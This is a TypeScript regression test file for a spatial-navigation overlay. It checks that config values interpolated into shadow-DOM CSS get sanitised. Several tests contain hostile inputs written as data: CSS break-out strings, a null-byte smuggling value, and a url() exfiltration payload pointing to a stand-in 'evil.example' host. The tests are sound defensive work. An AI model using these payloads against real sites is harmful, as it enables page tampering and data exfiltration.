/**
 * Adversarial tests for overlay CSS injection.
 *
 * The overlay builds a shadow-DOM stylesheet by interpolating config
 * values into a CSS template. Any string-typed config key that lands in a
 * CSS declaration must survive through a validator that returns
 * structurally-inert output — attacker-controlled characters must not
 * appear verbatim in the shadow-DOM CSS.
 *
 * Regression coverage for the disabledColor break-out vulnerability.
 */

import { test, describe, beforeEach, afterEach } from 'node:test';
import assert from 'node:assert/strict';

import { ensureOverlay, generateShadowCSS, refreshOverlayConfig } from '../core/overlay';
import { ensurePreviewElements } from '../core/preview';
import { getConfig } from '../core/config';
import { setupDomEnv, teardownDomEnv, createTestState } from './helpers/dom_env';

const globalScope = globalThis as { spatialNavConfig?: Record<string, unknown> };

beforeEach(() => setupDomEnv());
afterEach(() => teardownDomEnv());

function cssForDisabledColor(disabledColor: unknown): string {
    globalScope.spatialNavConfig = { disabledColor };
    try {
        return generateShadowCSS(getConfig());
    } finally {
        delete globalScope.spatialNavConfig;
    }
}

describe('generateShadowCSS — disabledColor injection guard', () => {
    test('accepts valid "r, g, b" triple', () => {
        const css = cssForDisabledColor('64, 128, 192');
        assert.match(css, /--sn-disabled-rgb: 64, 128, 192;/);
    });

    test('clamps out-of-range integers', () => {
        const css = cssForDisabledColor('9999, -5, 300');
        // 9999 → 255, -5 (regex allows only digits, so -5 fails to match and falls back),
        // 300 → 255. Pattern only accepts unsigned digits, so -5 triggers the fallback
        // for that channel — the whole parse falls back on malformed input.
        assert.match(css, /--sn-disabled-rgb: 128, 128, 128;/);
    });

    test('rejects CSS-breakout via closing brace', () => {
        const css = cssForDisabledColor('0,0,0; } body { display: none } :host { --x: 1');
        assert.match(css, /--sn-disabled-rgb: 128, 128, 128;/);
        // The attacker-specific tokens must not survive. The default stylesheet
        // legitimately includes `display: none` for the HUD, so we check for
        // the attacker's unique selector and variable name instead.
        assert.ok(!css.includes('body {'), 'must not leak attacker body selector');
        assert.ok(!css.includes('--x:'), 'must not leak attacker variable');
    });

    test('rejects url() exfiltration', () => {
        const css = cssForDisabledColor("128,128,128; --x: url('//evil.example/exfil?");
        assert.ok(!css.includes('evil.example'), 'must not leak url() exfiltration target');
        assert.ok(!css.includes('--x:'), 'must not leak attacker variables');
    });

    test('hex with trailing payload falls back (strict length check)', () => {
        const css = cssForDisabledColor('#ff0000; background: red');
        // Hex parse requires exactly 3 or 6 chars after `#`. Anything else
        // falls back to grey, preventing attacker payload smuggling via
        // trailing bytes on a valid-looking hex prefix.
        assert.match(css, /--sn-disabled-rgb: 128, 128, 128;/);
        assert.ok(!css.includes('background: red'), 'hex parse must not preserve trailing attacker payload');
    });

    test('rejects unicode null-byte smuggling', () => {
        const css = cssForDisabledColor('128,128,128\u0000; }body{display:none}');
        assert.match(css, /--sn-disabled-rgb: 128, 128, 128;/);
        assert.ok(!css.includes('display:none'), 'must not leak past null byte');
    });

    test('non-string input falls back to default', () => {
        const css = cssForDisabledColor(42);
        assert.match(css, /--sn-disabled-rgb: 128, 128, 128;/);
    });
});

describe('generateShadowCSS — color injection guard (regression)', () => {
    test('rejects CSS-breakout in color', () => {
        globalScope.spatialNavConfig = { color: 'red; } body { display: none } :host {' };
        try {
            const css = generateShadowCSS(getConfig());
            assert.ok(!css.includes('body {'), 'must not leak attacker body selector via color');
        } finally {
            delete globalScope.spatialNavConfig;
        }
    });
});

describe('overlay point-of-use numeric hardening (mutable published state)', () => {
    test('post-init config mutation cannot smuggle extreme z-index into the overlay host', () => {
        const state = createTestState([]);
        state.config.overlayZIndex = Number.MAX_SAFE_INTEGER;
        state.config.outlineWidth = 10000;
        state.config.outlineOffset = -10000;
        ensureOverlay(state.config, state);

        const host = document.getElementById('spatnav-focus-host');
        assert.ok(host);
        const z = Number.parseInt(host!.style.zIndex, 10);
        assert.ok(z <= 2147483644, `z-index must stay in valid int32 headroom, got ${host!.style.zIndex}`);
        assert.ok(z >= 1);
    });

    test('post-init safeAreaMargin mutation is clamped rather than making the ring vanish', () => {
        const state = createTestState([]);
        state.config.safeAreaMargin = Number.MAX_SAFE_INTEGER;
        state.config.overlayZIndex = 100;
        ensureOverlay(state.config, state);
        assert.equal(document.getElementById('spatnav-focus-host') !== null, true);
    });
});

describe('overlay recreation and runtime config refresh', () => {
    test('recreating the overlay invalidates detached preview element references', () => {
        const state = createTestState([]);
        ensureOverlay(state.config, state);
        const firstPreviews = ensurePreviewElements(state);
        assert.ok(firstPreviews);
        const firstLayer = state.previewLayer;
        assert.ok(firstLayer);

        ensureOverlay(state.config, state);

        assert.notEqual(state.previewLayer, firstLayer);
        assert.equal(state.previewElements, null);
        const secondPreviews = ensurePreviewElements(state);
        assert.ok(secondPreviews);
        assert.notEqual(secondPreviews!.right.container, firstPreviews!.right.container);
        assert.equal(secondPreviews!.right.container.parentElement, state.previewLayer);
    });

    test('refreshOverlayConfig updates shadow CSS, theme, and layer in place', () => {
        const state = createTestState([]);
        ensureOverlay(state.config, state);
        const host = state.overlayHost;
        const overlay = state.overlay;
        const previews = ensurePreviewElements(state);
        assert.ok(host && overlay && previews);

        state.config.color = '#ff0000';
        state.config.overlayTheme = 'high-contrast';
        state.config.overlayZIndex = 12345;
        refreshOverlayConfig(state.config, state);

        assert.equal(state.overlayHost, host, 'config refresh must not recreate the overlay host');
        assert.equal(state.overlay, overlay, 'config refresh must preserve overlay element state');
        assert.equal(state.previewElements, previews, 'config refresh must preserve preview references');
        assert.equal(host!.style.zIndex, '12345');
        assert.equal(host!.getAttribute('data-spatnav-theme'), 'high-contrast');
        assert.match(
            host!.shadowRoot?.querySelector('style')?.textContent ?? '',
            /--sn-focus-rgb: 255, 0, 0/
        );
    });
});
